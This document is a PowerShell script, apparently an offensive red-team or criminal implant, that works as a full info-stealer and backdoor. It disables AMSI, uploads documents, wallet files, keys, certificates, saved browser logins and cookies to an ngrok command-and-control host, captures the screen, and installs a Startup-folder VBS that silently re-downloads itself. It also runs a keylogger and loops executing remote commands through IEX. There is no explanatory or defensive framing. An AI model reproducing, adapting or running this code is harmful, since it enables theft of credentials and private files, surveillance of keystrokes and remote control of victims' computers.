# payload.ps1 - @RedLineCyberAU 2025
$C2 = "https://43702148b34c.ngrok-free.app "
$ID = "$env:COMPUTERNAME-$env:USERNAME"

# --- AMSI BYPASS ---
$a=[Ref].Assembly.GetTypes();Foreach($b in $a) {if ($b.Name -like "*iUt*") {$c=$b}}
$d=$c.GetFields('NonPublic,Static');Foreach($e in $d) {if ($e.Name -like "*xt*") {$e.SetValue($null,$null)}}

# --- EXFIL & DELETE ---
function Exfil($path, $name) {
    if (Test-Path $path) {
        $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($path))
        IWR "$C2/exfil" -Method POST -Body "BASE64:$b64" -Headers @{"X-Filename"=$name} -UseBasicParsing | Out-Null
        IWR "$C2/log.txt" -Method POST -Body "[$ID] EXFIL: $name" -UseBasicParsing | Out-Null
    }
}
function Delete($path) {
    if (Test-Path $path) {
        rm $path -Force -Recurse -ErrorAction SilentlyContinue
        IWR "$C2/log.txt" -Method POST -Body "[$ID] DELETED: $path" -UseBasicParsing | Out-Null
    }
}

# --- JUICY EXTENSIONS ---
$juicy = @("*.exe","*.svg","*.ps1","*.bat","*.vbs","*.db","*.sqlite","*.pdf","*.docx","*.txt","*.csv","*.xlsx","*.zip","*.rar","*.7z","*.json","*.dat","*.config","*.wallet","*.key","*.pem","*.cer","*.crt","*.ovpn","*.rdp","Login Data","Cookies","Web Data")

# --- FOLDERS TO SCAN ---
$folders = @(
    "$env:USERPROFILE\Downloads",
    "$env:USERPROFILE\Documents",
    "$env:USERPROFILE\Desktop",
    "$env:USERPROFILE\OneDrive",
    "$env:APPDATA",
    "$env:LOCALAPPDATA"
)

# --- AUTO-EXFIL ALL JUICY FILES ---
foreach ($folder in $folders) {
    if (Test-Path $folder) {
        foreach ($ext in $juicy) {
            Get-ChildItem $folder -Recurse -Include $ext -ErrorAction SilentlyContinue | % {
                Exfil $_.FullName $_.Name
            }
        }
    }
}

# --- BROWSER COOKIES ---
@(
    "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Cookies",
    "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Cookies",
    "$env:APPDATA\Mozilla\Firefox\Profiles\*.default-release\cookies.sqlite"
) | % { Get-ChildItem $_ -ErrorAction SilentlyContinue | % { Exfil $_.FullName "cookies_$(Split-Path (Split-Path $_.FullName -Parent) -Leaf).db" } }

# --- SCREENSHOT ---
Add-Type -A System.Windows.Forms
$b = New-Object Drawing.Bitmap 1920,1080
$g = [Drawing.Graphics]::FromImage($b)
$g.CopyFromScreen(0,0,0,0,$b.Size)
$ms = New-Object IO.MemoryStream
$b.Save($ms, [Drawing.Imaging.ImageFormat]::Png)
$b64 = [Convert]::ToBase64String($ms.ToArray())
IWR "$C2/exfil" -Method POST -Body "BASE64:$b64" -Headers @{"X-Filename"="screen_$(Get-Date -f 'yyyyMMdd_HHmmss').png"} -UseBasicParsing | Out-Null

# --- PERSISTENCE ---
$p = "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\sys.vbs"
$v = "Set WshShell = CreateObject(\"WScript.Shell\"): WshShell.Run \"powershell -w hidden -ep bypass -c IEX (New-Object Net.WebClient).DownloadString('$C2/payload.ps1')\", 0"
if (!(Test-Path $p)) { $v | Out-File $p -Encoding ASCII }

# --- KEYLOGGER ---
Start-Job -ScriptBlock {
    $k=@();$a=Add-Type -MemberDefinition '[DllImport("user32.dll")] public static extern int GetAsyncKeyState(int vKey);' -Name "K" -Namespace API -PassThru
    while ($true) {
        for ($i=8;$i -le 254;$i++) {
            if ($a::GetAsyncKeyState($i) -eq -32767) {
                $k+=[char]$i
                if ($k.Count -gt 10) {
                    IWR "$using:C2/keys.txt" -Method POST -Body ($k -join '') -UseBasicParsing | Out-Null
                    $k=@()
                }
            }
        }
        Start-Sleep -Milliseconds 100
    }
}

# --- MAIN LOOP ---
while ($true) {
    try {
        $enc = (IWR "$C2/cmd.txt" -UseBasicParsing).Content.Trim()
        if ($enc -eq "V0FJVCA=" -or $enc -eq "") { Start-Sleep -Seconds 7; continue }
        if ($enc -eq "RVhJVA==") { exit }
        $cmd = [Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($enc))
        $out = switch -Regex ($cmd) {
            "REVMRVRFIC4q" { $p=$Matches[1]; Delete $p; "DELETED: $p" }
            "RVhGSUwgKC4qKQ==" { $p=$Matches[1]; Exfil $p ([IO.Path]::GetFileName($p)); "SENT: $p" }
            default { IEX $cmd 2>&1 | Out-String }
        }
        IWR "$C2/log.txt" -Method POST -Body "[$ID] $out" -UseBasicParsing | Out-Null
    } catch {}
    Start-Sleep -Seconds 7
}
